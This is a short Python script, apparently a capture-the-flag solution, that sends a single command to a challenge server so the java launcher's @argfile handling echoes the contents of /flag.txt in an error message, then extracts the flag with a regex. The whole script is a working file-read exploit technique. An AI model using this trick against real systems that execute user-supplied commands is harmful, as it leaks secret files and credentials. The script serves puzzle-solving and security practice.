#!/usr/bin/env python3
# Untested against the live service (no local repro: sandbox runs binaries only).
# Idea: the server splits the line on whitespace and execs it without a shell.
# The runtime image is distroless (no cat), but the java launcher accepts an
# @argfile. Its first token is taken as the main class name, so the launcher
# error "Could not find or load main class <token>" echoes the flag line.
import re
import sys

CMD = "/usr/bin/java @/flag.txt"
FLAG_RE = re.compile(r"[A-Za-z0-9_]+\{[^\s}]*\}")


def main() -> None:
    # Server prints "$ " banner, then waits for one command line.
    sys.stdout.write(CMD + "\n")
    sys.stdout.flush()
    data = sys.stdin.read()  # server closes the connection after one command
    sys.stderr.write(data)
    m = FLAG_RE.search(data)
    if m:
        sys.stderr.write("FLAG: " + m.group(0) + "\n")
    else:
        sys.stderr.write("no flag-shaped token found in output\n")


if __name__ == "__main__":
    main()
